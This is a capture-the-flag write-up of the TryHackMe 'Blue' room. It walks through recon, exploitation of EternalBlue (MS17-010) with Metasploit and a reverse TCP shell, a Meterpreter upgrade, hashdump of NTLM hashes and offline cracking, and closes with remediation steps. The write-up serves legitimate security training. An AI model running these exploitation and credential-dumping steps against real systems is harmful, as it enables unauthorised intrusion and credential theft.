# Writeup — Blue (EternalBlue · CVE-2017-0144)

[![Room](https://img.shields.io/badge/TryHackMe-Blue-blue?style=flat-square)](https://tryhackme.com/room/blue)
[![CVE](https://img.shields.io/badge/CVE-2017--0144-critical?style=flat-square)](https://nvd.nist.gov/vuln/detail/CVE-2017-0144)
[![CVSS](https://img.shields.io/badge/CVSS-9.3_Critical-red?style=flat-square)](.)
[![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green?style=flat-square)](.)
[![Result](https://img.shields.io/badge/Result-NT_AUTHORITY\SYSTEM-success?style=flat-square)](.)

## Overview

> EternalBlue is the NSA exploit leaked by the Shadow Brokers in 2017 and weaponized in the WannaCry and NotPetya ransomware attacks that caused billions in global damage. This room demonstrates why unpatched SMB services are catastrophic.

| Field | Value |
|-------|-------|
| **Target OS** | Windows 7 SP1 |
| **Vulnerability** | MS17-010 — SMBv1 buffer overflow |
| **CVE** | CVE-2017-0144 |
| **CVSS Score** | 9.3 Critical |
| **Attack Vector** | Network / No Authentication |
| **Result** | NT AUTHORITY\SYSTEM (full control) |

---

## Environment

```
Attacker:  Kali Linux
Target:    10.10.x.x (TryHackMe VPN)
```

---

## Phase 1 — Reconnaissance

```bash
nmap -sV -sC -O 10.10.x.x
```

**Output (relevant):**
```
PORT    STATE SERVICE      VERSION
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds Windows 7 Professional 7601 Service Pack 1

Host script results:
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0144
|     Risk factor: HIGH
```

**Key finding:** Port 445 open, `smb-vuln-ms17-010` script confirms the target is **vulnerable** to EternalBlue. The NSE script `--script vuln` or `--script smb-vuln-ms17-010` automates this check.

---

## Phase 2 — Vulnerability Analysis

MS17-010 exploits a critical buffer overflow in **SMBv1** (Server Message Block version 1) — a legacy file-sharing protocol. The vulnerability allows an unauthenticated attacker to execute arbitrary code with **SYSTEM privileges**.

**Why it's still relevant:**
- Many legacy Windows systems in enterprise environments still run SMBv1
- WannaCry (2017) and NotPetya (2017) used this exact exploit
- Unpatched systems remain common in internal networks

---

## Phase 3 — Exploitation

```bash
msfconsole -q

msf6 > search ms17-010

# Use the EternalBlue exploit module
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 10.10.x.x
msf6 exploit(ms17_010_eternalblue) > set LHOST 10.x.x.x   # TryHackMe VPN IP
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/shell/reverse_tcp
msf6 exploit(ms17_010_eternalblue) > run
```

**Output:**
```
[*] Started reverse TCP handler on 10.x.x.x:4444
[*] 10.10.x.x:445 - Connecting to target for exploitation.
[+] 10.10.x.x:445 - Connection established for exploitation.
[+] 10.10.x.x:445 - Target OS selected valid for OS indicated by SMB reply
[*] 10.10.x.x:445 - CORE raw buffer dump (42 bytes)
[+] 10.10.x.x:445 - Starting non-paged pool grooming
[+] 10.10.x.x:445 - Sending SMBv2 buffers
[+] 10.10.x.x:445 - Triggering free of corrupted buffer.
[*] Sending stage (336 bytes) to 10.10.x.x
[*] Command shell session 1 opened
```

---

## Phase 4 — Shell Upgrade to Meterpreter

The initial shell is a basic cmd.exe. Upgrading to Meterpreter unlocks a much richer post-exploitation toolkit.

```bash
# In msfconsole — background the current session and upgrade
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(shell_to_meterpreter) > set SESSION 1
msf6 post(shell_to_meterpreter) > run

# Now interact with the Meterpreter session
msf6 > sessions -i 2
meterpreter >
```

---

## Phase 5 — Post-Exploitation

### Verify Access Level

```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

`NT AUTHORITY\SYSTEM` is the **highest privilege level** on Windows — equivalent to root on Linux.

### Process Migration (Stability)

```bash
meterpreter > ps
# Find a stable SYSTEM process (e.g., spoolsv.exe PID 1234)
meterpreter > migrate 1234
[*] Migrating from 1836 to 1234...
[*] Migration completed successfully.
```

Migrating into a stable process prevents the shell from dying if the original exploit process crashes.

### Credential Dumping

```bash
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Jon:1000:aad3b435b51404eeaad3b435b51404ee:ffb43f0de35be4d9917ac0cc8ad57f8d:::
```

The NTLM hash for user **Jon** can be cracked offline:

```bash
# Using John the Ripper
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

# Result: alqfna22
```

### Flag Collection

```bash
meterpreter > search -f flag*.txt
# flag1.txt → C:\
# flag2.txt → C:\Windows\System32\config\
# flag3.txt → C:\Users\Jon\Documents\
```

---

## Findings Summary

| # | Finding | Severity |
|---|---------|----------|
| 1 | SMBv1 enabled — EternalBlue exploitable | 🔴 Critical |
| 2 | No patch MS17-010 applied (KB4012212) | 🔴 Critical |
| 3 | Weak user password crackable from rockyou | 🟠 High |
| 4 | Firewall allows inbound SMB (445) | 🟠 High |

## Remediation

1. **Immediate:** Apply Microsoft patch **KB4012212** (or disable SMBv1 entirely)
2. **Short-term:** Block inbound SMB at the firewall (port 445) from untrusted networks
3. **Ongoing:** Enforce strong password policies and regular credential audits

---

## Key Takeaways

- A **single unpatched service** on a network-accessible port equals full system compromise
- EternalBlue requires **zero authentication** — no credentials needed whatsoever
- NTLM hashes from `hashdump` can be cracked offline or used in Pass-the-Hash attacks
- Process migration is essential for stable post-exploitation sessions in Metasploit

---

🌐 [Portfolio](https://ltrujillo96.github.io) · ⚠️ *Educational purposes only — TryHackMe controlled environment*
